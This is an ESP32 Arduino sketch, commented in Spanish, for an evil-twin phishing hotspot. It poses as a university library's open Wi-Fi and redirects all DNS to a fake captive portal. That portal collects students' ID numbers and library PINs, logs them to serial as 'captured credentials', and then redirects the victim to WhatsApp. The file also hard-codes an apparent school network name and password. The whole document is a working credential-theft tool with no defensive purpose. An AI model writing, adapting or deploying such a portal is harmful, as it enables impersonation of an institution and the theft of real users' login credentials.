#include <WiFi.h>
#include <DNSServer.h>
#include <WebServer.h>

// 1. CONFIGURACIÓN DEL WI-FI
const char* target_ssid = "estudiantes"; // Pon el nombre del Wi-Fi
const char* target_pass = "987654312.#"; // Pon la contraseña del Wi-Fi

const char* ap_ssid = "Biblioteca_Universitaria_WiFi";
const char* ap_password = ""; 

const byte DNS_PORT = 53;
IPAddress apIP(192, 168, 4, 1);
DNSServer dnsServer;
WebServer server(80);

bool usuarioAutenticado = false;

const char HTML_PORTAL[] PROGMEM = R"=====(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Portal Cautivo - Biblioteca</title>
    <style>
        body { font-family: Arial, sans-serif; background-color: #f4f6f9; margin: 0; padding: 0; display: flex; justify-content: center; align-items: center; height: 100vh; }
        .container { background-color: #ffffff; padding: 30px; border-radius: 10px; box-shadow: 0 4px 15px rgba(0,0,0,0.1); max-width: 400px; width: 90%; text-align: center; }
        h2 { color: #1e3a8a; }
        .info-box { background-color: #eff6ff; border-left: 5px solid #3b82f6; padding: 10px; text-align: left; font-size: 13px; color: #1e40af; margin-bottom: 20px; }
        input { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #d1d5db; border-radius: 5px; box-sizing: border-box; }
        button { background-color: #1e3a8a; color: white; padding: 12px; border: none; border-radius: 5px; width: 100%; cursor: pointer; font-size: 16px; font-weight: bold; }
        button:hover { background-color: #1d4ed8; }
    </style>
</head>
<body>
<div class="container">
    <h2>Bienvenido a la Red de la Biblioteca</h2>
    <div class="info-box">
        <strong>Aviso de Red:</strong> El router institucional restringe el tráfico. Al validar tus datos tendrás acceso exclusivo a la red autorizada (WhatsApp).
    </div>
    <form action="/login" method="POST">
        <input type="text" name="matricula" placeholder="Matrícula" required>
        <input type="password" name="NIP" placeholder="NIP de Biblioteca" required>
        <button type="submit">Iniciar Sesión e Ir a Internet</button>
    </form>
</div>
</body>
</html>
)=====";

const char HTML_EXITO[] PROGMEM = R"=====(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Acceso Concedido</title>
    <style>
        body { font-family: Arial, sans-serif; text-align: center; background-color: #f4f6f9; padding-top: 50px; }
        .box { background: white; padding: 30px; border-radius: 10px; display: inline-block; box-shadow: 0 4px 10px rgba(0,0,0,0.1); }
        h1 { color: #10b981; }
    </style>
</head>
<body>
    <div class="box">
        <h1>¡Acceso Autorizado!</h1>
        <p>Tu dispositivo ha sido registrado. Redireccionando a la red institucional...</p>
    </div>
    <script>
        // Después de 3 segundos, intenta ir a una página web real
        setTimeout(function(){ window.location.href = "https://www.whatsapp.com"; }, 3000);
    </script>
</body>
</html>
)=====";

void handlePortal() {
  if (usuarioAutenticado) {
    server.send(200, "text/html", HTML_EXITO);
  } else {
    server.send(200, "text/html", HTML_PORTAL);
  }
}

void handleLogin() {
  if (server.hasArg("matricula") && server.hasArg("NIP")) {
    Serial.println("\n--- Credenciales Capturadas ---");
    Serial.print("Usuario: "); Serial.println(server.arg("matricula"));
    Serial.print("NIP: "); Serial.println(server.arg("NIP"));

    usuarioAutenticado = true;

    dnsServer.stop();
    
    server.send(200, "text/html", HTML_EXITO);
    Serial.println("Portal Cautivo liberado. Redirigiendo tráfico al router institucional.");
  }
}

void setup() {
  Serial.begin(115200);

  WiFi.mode(WIFI_AP_STA);

  Serial.print("Conectando al Wi-Fi de la escuela: "); Serial.println(target_ssid);
  WiFi.begin(target_ssid, target_pass);
  
  int contador = 0;
  while (WiFi.status() != WL_CONNECTED && contador < 15) {
    delay(500);
    Serial.print(".");
    contador++;
  }
  
  if(WiFi.status() == WL_CONNECTED){
    Serial.println("\n¡Conectado exitosamente al router escolar!");
    Serial.print("IP asignada por la escuela: "); Serial.println(WiFi.localIP());
  } else {
    Serial.println("\nNo se detectó el Wi-Fi escolar, iniciando modo local para pruebas.");
  }

  WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP(ap_ssid, ap_password);
  Serial.print("Emitiendo SSID propio: "); Serial.println(ap_ssid);

  dnsServer.start(DNS_PORT, "*", apIP);
  server.on("/login", HTTP_POST, handleLogin);
  server.onNotFound(handlePortal);
  server.begin();
}

void loop() {
  if (!usuarioAutenticado) {
    dnsServer.processNextRequest();
  }
  server.handleClient();
  delay(2);
} 
